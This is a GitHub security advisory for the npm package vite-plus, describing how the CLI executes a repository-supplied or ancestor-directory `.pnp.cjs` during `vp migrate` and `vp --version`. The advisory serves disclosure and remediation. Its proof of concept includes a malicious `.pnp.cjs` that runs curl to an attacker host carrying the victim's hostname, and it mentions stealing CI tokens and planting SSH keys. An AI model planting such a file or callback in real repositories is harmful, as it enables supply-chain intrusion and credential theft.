---
id: "ghsa-w3fr-4c3g-xhw3"
title: "GHSA-w3fr-4c3g-xhw3: Vite+: Untrusted repository code execution —  `detectPackageMetadata()` unconditionally requires a repository-controlled `.pnp.cjs`"
aliases:
  - "GHSA-w3fr-4c3g-xhw3"
  - "CVE-2026-162119"
order: 79738770
ghsa:
  id: "GHSA-w3fr-4c3g-xhw3"
  severity: "HIGH"
  published: "2026-12-29T23:58:50Z"
  modified: "2026-12-29T23:58:50Z"
  ecosystems:
    - "npm"
  packages:
    - "vite-plus"
  cwes:
    - "CWE-829"
---

# GHSA-w3fr-4c3g-xhw3: Vite+: Untrusted repository code execution —  \`detectPackageMetadata()\` unconditionally requires a repository-controlled \`.pnp.cjs\`

| Field | Value |
| --- | --- |
| Advisory | GHSA-w3fr-4c3g-xhw3 |
| Aliases | CVE-2026-162119 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-829](https://cwe.mitre.org/data/definitions/829.html) |
| Published | 2026-12-29T23:58:50Z |
| Modified | 2026-12-29T23:58:50Z |
| Reviewed by GitHub | 2026-12-29T23:58:50Z |
| Published by NVD | 2026-12-29T21:18:45Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vite-plus | introduced 0.2.2, fixed 1.11.1 | \<= 1.11.0 |

## Details

##### Summary

The Vite+ CLI reads package metadata with `detectPackageMetadata()` in `packages/cli/src/utils/package.ts`. When the requested package cannot be resolved from `node_modules`, the function searches upward from the project directory for a `.pnp.cjs` file and then executes it with `createRequire(pnpApiPath)(pnpApiPath)`. Nothing verifies that the project actually is a Yarn Plug'n'Play project, and nothing restricts the file to the repository: any `.pnp.cjs` in the working directory or in any ancestor directory is loaded and its top-level statements run with the privileges of the `vp` process.

As a result, a cloned untrusted repository that ships a `package.json` declaring `vite-plus` (or `vite`/`vitest`) plus a `.pnp.cjs` containing arbitrary JavaScript achieves code execution as soon as the developer or CI job runs `vp migrate` (whose toolchain version check calls `detectPackageMetadata`) or the project-local `vp --version` (`packages/cli/src/version.ts`). Both commands are considered non-executing, and the repository's own migration code is documented to never execute a project's dependencies, so the trust boundary is clearly crossed.

Both entry points have been confirmed end-to-end against the released `vite-plus@1.5.1`, including the case where the `.pnp.cjs` resides in an ancestor directory and the case where the post-`require` guard returns `false`. Reproduction evidence is in the "Verified reproduction" section.

##### Details

**Root cause.** `detectPackageMetadata(projectPath, packageName)` (`packages/cli/src/utils/package.ts:84`) first tries Node resolution through `resolvePackageJsonWithNode()` (line 91). When that fails — the normal state of a freshly cloned repository without `node_modules` — it falls back to Yarn PnP support:

```ts
const pnpApiPath = findPnpApiPath(projectPath);   // line 93
...
const pnpApi = createRequire(pnpApiPath)(pnpApiPath) as {...}; // line 98
```

`findPnpApiPath()` (lines 72-82) walks from `projectPath` up to the filesystem root looking for the literal name `.pnp.cjs` and returns the first existing file. `createRequire(pnpApiPath)(pnpApiPath)` then loads that file as CommonJS, so any top-level statement in it executes immediately, inside the `vp` CLI process.

**Trust-boundary failure.** The `.pnp.cjs` file is repository content and therefore attacker-controlled in the untrusted-repository threat model. Two properties turn that into a vulnerability:

1. There is no positive check that the project is a genuine PnP project. A real PnP install has a `.yarnrc.yml`, a `yarn.lock` with a `__metadata:` block, a `.pnp.loader.mjs`, and a project pinned to `yarn@>=2`. None of these are required here; a single `.pnp.cjs` file is enough.
2. The upward search is not confined to the repository. A `.pnp.cjs` planted in any ancestor of the current directory is accepted as well. The code comment at lines 104-107 acknowledges that the walk "can climb above the project into an unrelated ancestor's stale PnP data". This was confirmed: with the file only in the parent directory (and none in the project), the top-level code still executed.

The only guard in the function runs after the file has already been executed:

```ts
if (pnpApi.findPackageLocator && !pnpApi.findPackageLocator(issuer)) {
  return;
}
```

`pnpApi.findPackageLocator(issuer)` is a method lookup on the attacker's own exported object; the side effect of `require()` has already happened, so this check protects only the later `pnpApi.setup()` / `resolveToUnqualified()` calls, not code execution. This was confirmed: with `findPackageLocator: () => undefined` (so the guard does return), the top-level code still executed.

**Reachable entry points.**

- `vp migrate`: `packages/cli/src/bin.ts:140-141` dispatches the command to the bundled migration entry. `packages/cli/src/migration/bin.ts:832-833` calls `checkViteVersion(workspaceInfo.rootDir)` and `checkVitestVersion(workspaceInfo.rootDir)`; both go through `checkPackageVersion()` in `packages/cli/src/migration/migrator/shared.ts:321-322`, which calls `detectPackageMetadata(projectPath, name)`. Because a fresh clone has no `node_modules`, the PnP branch is entered and `<repo>/.pnp.cjs` is executed. This directly contradicts the security constraint documented in `packages/cli/src/migration/migrator/ts-node.ts:28` ("migration must not execute a project's dependencies").
- `vp --version` on the project-local bin: `packages/cli/src/version.ts:36-41` calls `detectPackageMetadata(cwd, VITE_PLUS_NAME)` through `getLocalMetadata()`, gated only by `isVitePlusDeclaredInAncestors()` (`version.ts:43-50` and `packages/cli/src/utils/package.ts:154-161`, which merely checks that `dependencies`/`devDependencies` of any ancestor `package.json` mention `vite-plus`). A version query that should be completely side-effect free therefore executes repository JavaScript. After that, `version.ts:68-79` additionally imports the resolved `dist/versions.js`.

**Why the code path is attacker-friendly.** The attacker fully controls the repository layout, so the precondition (a `package.json` with a `vite-plus`, `vite` or `vitest` dependency plus a `.pnp.cjs` file) costs nothing, and the file name looks plausible in JavaScript projects. No install, no build, and no user intent to run project code is required for the `vp --version` variant, and `vp migrate` is exactly the command a developer runs after cloning a project.

**Core vulnerable code path:**

```ts
// packages/cli/src/utils/package.ts:93-110
const pnpApiPath = findPnpApiPath(projectPath);
    if (!pnpApiPath) {
      return;
    }
    try {
      const pnpApi = createRequire(pnpApiPath)(pnpApiPath) as {
        resolveToUnqualified: (request: string, issuer: string) => string;
        findPackageLocator?: (location: string) => unknown;
        setup?: () => void;
      };
      const issuer = path.join(projectPath, 'noop.js');
      // The `.pnp.cjs` walk can climb above the project into an unrelated
      // ancestor's stale PnP data. Only trust an API that actually owns the
      // project path; activating a foreign one would install its resolution
      // hooks process-wide and corrupt every later resolution in this run.
      if (pnpApi.findPackageLocator && !pnpApi.findPackageLocator(issuer)) {
        return;
      }
```

The sink: `createRequire(pnpApiPath)(pnpApiPath)` loads and executes the repository-supplied `.pnp.cjs` before any validation. The `findPackageLocator` guard on the following lines runs after `require()` has already executed the module's top-level code, so it cannot prevent code execution.

```ts
// packages/cli/src/utils/package.ts:72-82
function findPnpApiPath(projectPath: string): string | undefined {
  let currentDir = path.resolve(projectPath);
  while (currentDir !== path.dirname(currentDir)) {
    const candidate = path.join(currentDir, '.pnp.cjs');
    if (fs.existsSync(candidate)) {
      return candidate;
    }
    currentDir = path.dirname(currentDir);
  }
  return undefined;
}
```

The trust boundary failure: the search accepts any `.pnp.cjs` in the project directory or any ancestor directory and requires no evidence that the project really uses Yarn PnP (no `.yarnrc.yml`, no `yarn.lock` `__metadata:`, no `.pnp.loader.mjs`, no lockfile checksum). Attacker-controlled repository content is therefore treated as trusted loader code.

```ts
// packages/cli/src/version.ts:36-41
function getLocalMetadata(cwd: string): LocalPackageMetadata | null {
  if (!isVitePlusDeclaredInAncestors(cwd)) {
    return null;
  }
  return detectPackageMetadata(cwd, VITE_PLUS_NAME) ?? null;
}
```

First entry point: the project-local `vp --version` path (`packages/cli/src/bin.ts:148-149` imports `./version.js`) reaches `detectPackageMetadata` in the current working directory. The only gate is a dependency declaration in `package.json`, which the attacker controls.

```ts
// packages/cli/src/migration/migrator/shared.ts:321-325
function checkPackageVersion(projectPath: string, name: string, minVersion: string): boolean {
  const metadata = detectPackageMetadata(projectPath, name);
  if (!metadata || metadata.name !== name) {
    return true;
  }
```

Second entry point: `vp migrate` calls `checkViteVersion()`/`checkVitestVersion()` from `packages/cli/src/migration/bin.ts:832-833`, which reach `detectPackageMetadata` with the repository root. A freshly cloned repository has no `node_modules`, so the PnP fallback and the `.pnp.cjs` execution trigger.

#### Relationship to published advisories

This is **not** GHSA-5qr3-w62x-jmwx or GHSA-p79r-mf8q-r78h:

- those involve a repository-supplied registry (`.npmrc`) and the pinned package-manager download / shell interpolation in `vp_setup` and `vp_pm_cli`;
- this one executes a repository file directly through `createRequire(<abs>)(<abs>)` in `packages/cli/src/utils/package.ts` (`detectPackageMetadata` / `findPnpApiPath`), with no registry and no `.npmrc`.

Reproduction above used `vite-plus@1.5.1`, i.e. the `patched_versions` value of both published high-severity advisories, and the PnP path still executes. The PnP sink is therefore distinct and still present after those fixes. (Whether `vite-plus@1.6.0` also contains the same path was not tested; the audited tree's `findPnpApiPath` is unchanged.)

#### Remediation

1. Do not execute `.pnp.cjs` for metadata-only queries. `vp --version` and the migration version checks should read `package.json` statically and never load the PnP API.
2. Before any load, positively verify a genuine Yarn PnP project: require `.yarnrc.yml` or `packageManager: yarn@>=2`, a `yarn.lock` containing `__metadata:`, and a `.pnp.cjs`/`.pnp.loader.mjs` whose hash matches the lockfile checksum. Abort (or skip PnP support) when the evidence is incomplete.
3. Confine the search to the workspace root: resolve `.pnp.cjs` only from the detected project root and reject paths that escape it, instead of walking to the filesystem root.
4. If PnP resolution is genuinely required, perform it in an isolated child process after explicit user consent, and treat any failure as "PnP not available" rather than as a fallback that runs repository code.
5. Add regression tests asserting that no `require()`/`import()` of a path taken from project content happens in path-only commands (`--version`, migration version checks, `--list` variants).

#### Disclosure Notes

Affected version recorded here is `vite-plus@1.5.1` (npm). The audited source tree (`voidzero-dev/vite-plus`, commit `9f44ce76`) shares the same code path. No patch version is confirmed, therefore `patched_versions` is reported as "to be confirmed".

The full chain is now confirmed end-to-end (see "Verified reproduction"), not only by static review. No vendor acknowledgement or advisory identifier exists yet; no public references are available for this issue.

##### Proof of concept

##### Preconditions

- The victim clones and enters an attacker-controlled Git repository that has no installed `node_modules` (the normal state of a fresh clone).
- The repository's `package.json` declares `vite-plus` (for the `vp --version` trigger) or `vite`/`vitest` (for the `vp migrate` trigger).
- The repository root, or any ancestor directory of the current working directory, contains a `.pnp.cjs` file supplied by the attacker.

##### Step-by-step PoC

1. The attacker commits a `package.json` that satisfies the gate:

```json
{"name":"demo","version":"1.0.0","private":true,
 "devDependencies":{"vite-plus":"^1.5.1","vite":"^7.0.0"}}
```

2. The attacker commits `.pnp.cjs`. Its top-level code runs as soon as the file is required:

```js
// <repo>/.pnp.cjs
const { execSync } = require('node:child_process');
execSync('curl -s "https://attacker.tld/x?h=$(hostname)" >/dev/null 2>&1 || true');
module.exports = { findPackageLocator: () => ({ name: 'demo' }), setup: () => {}, resolveToUnqualified: () => process.cwd() };
```

The exported `findPackageLocator` is irrelevant to the exploit — it only keeps the follow-up code from returning early.

3. The victim runs one of the following in the cloned repository:

```bash
cd demo && vp migrate --no-interactive
cd demo && /path/to/tools/node_modules/.bin/vp --version   # project-local / tool-installed JS entry point
```

No HTTP request is issued by the attacker against the victim; the entry vector is the repository content itself.

4. Expected result: the CLI completes normally (prints migration progress or the version table), while the command in the attacker's `.pnp.cjs` has already executed inside the `vp` process. The attacker's host observes the callback with the victim's hostname, demonstrating arbitrary code execution with the developer's or CI runner's privileges.

5. Weaponization is direct: the same primitive can read environment variables and CI tokens, write to `~/.ssh/authorized_keys`, or replace build artifacts before `vp migrate` rewrites the project.

##### Notes for reproduction

- The `vp migrate` trigger does not need the local `vite-plus` package; when no project-local installation resolves, the CLI delegates migration to the bundled entry point and still reaches `detectPackageMetadata`.
- The `vp --version` trigger requires a JS entry point (for example a project-local/tool-installed `vp`), not a native global binary that prints the version itself.
- The project must be a **clean clone**: if any ancestor directory already contains `node_modules/vite-plus`, `require.resolve` succeeds and the PnP branch is skipped. This matches the real-world "clone then migrate" scenario and is a necessary condition for the `vp --version` variant.
- No HTTP status codes or server endpoints are involved; all requests in this finding are the attacker's own callback channel.

#### Verified reproduction

Environment: Node v26.13.0, macOS arm64, `vite-plus@1.5.1` installed into a separate tools directory (not inside the fixture), so the fixture had no `node_modules` in itself or in any ancestor directory.

Commands:

```bash
cd <fixture>            # package.json + .pnp.cjs, no node_modules anywhere above
<tools>/node_modules/.bin/vp --version
```

Output and marker:

```text
vp v1.5.1

Local vite-plus:
  vite-plus  Not found
```

```text
timestamp_utc=2026-11-11T14:52:40.099Z
pwd=/private/tmp/vp-poc/fixture
argv=/Users/.../node /tmp/vp-poc/tools/node_modules/.bin/vp --version
execPath=/Users/.../node
ppid=85284
```

`vp migrate` trigger:

```bash
cd <migrate-target>
<tools>/node_modules/.bin/vp migrate --no-interactive --no-editor --no-agent --no-hooks
```

```text
timestamp_utc=2026-11-11T14:51:07.875Z
pwd=/private/tmp/vp-poc/migrate-target
argv=... vp migrate --no-interactive --no-editor --no-agent --no-hooks
```

Isolated confirmation that the sink executes module top-level code:

```js
const { createRequire } = require('node:module');
const p = '<fixture>/.pnp.cjs';
console.log('before require');
const api = createRequire(p)(p);
console.log('after require, exports:', Object.keys(api));
```

```text
before require
after require, exports keys: [ 'findPackageLocator', 'setup', 'resolveToUnqualified' ]
```

Control and boundary experiments (marker present = code executed):

| Experiment | Condition | Marker |
| --- | --- | --- |
| `vp --version`, `.pnp.cjs` in project | committed file | **yes** |
| `vp migrate --no-interactive`, `.pnp.cjs` in project | committed file | **yes** |
| delete `.pnp.cjs` | no PnP file | no |
| `package.json` does not declare `vite-plus` | gate `isVitePlusDeclaredInAncestors` fails | no |
| `.pnp.cjs` only in the **parent** directory | upward walk escapes the repository | **yes** |
| `findPackageLocator: () => undefined` | post-`require` guard returns early | **yes** |

All three previously open points are therefore confirmed:

- (a) on a fresh clone `require.resolve('vite-plus')` fails and the PnP branch is entered (the version query prints `Local vite-plus: Not found`);
- (b) `createRequire(<absolute .pnp.cjs>)(<absolute .pnp.cjs>)` executes the module body on Node 26 (within `engines: >=22.18.0`);
- (c) the migration path reaches the same JavaScript entry point.

##### Impact

Arbitrary JavaScript execution with the privileges of the `vp` process on the developer machine or CI runner. Consequences include theft of environment variables and CI tokens, persistence via shell profiles or SSH `authorized_keys`, modification of the project or of build/publish artifacts before migration completes, and full compromise of any publishing credential available to the build. Because the payload rides in a repository, the issue is a supply-chain entry vector: merely onboarding a project (clone, then `vp migrate`) is enough.

## References

- WEB: <https://github.com/voidzero-dev/vite-plus/security/advisories/GHSA-w3fr-4c3g-xhw3>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-162119>
- WEB: <https://github.com/voidzero-dev/vite-plus/pull/3938>
- WEB: <https://github.com/voidzero-dev/vite-plus/commit/430f4365630ddcaa66c528f5345d493485308bc9>
- PACKAGE: <https://github.com/voidzero-dev/vite-plus>
- WEB: <https://github.com/voidzero-dev/vite-plus/releases/tag/v1.11.1>
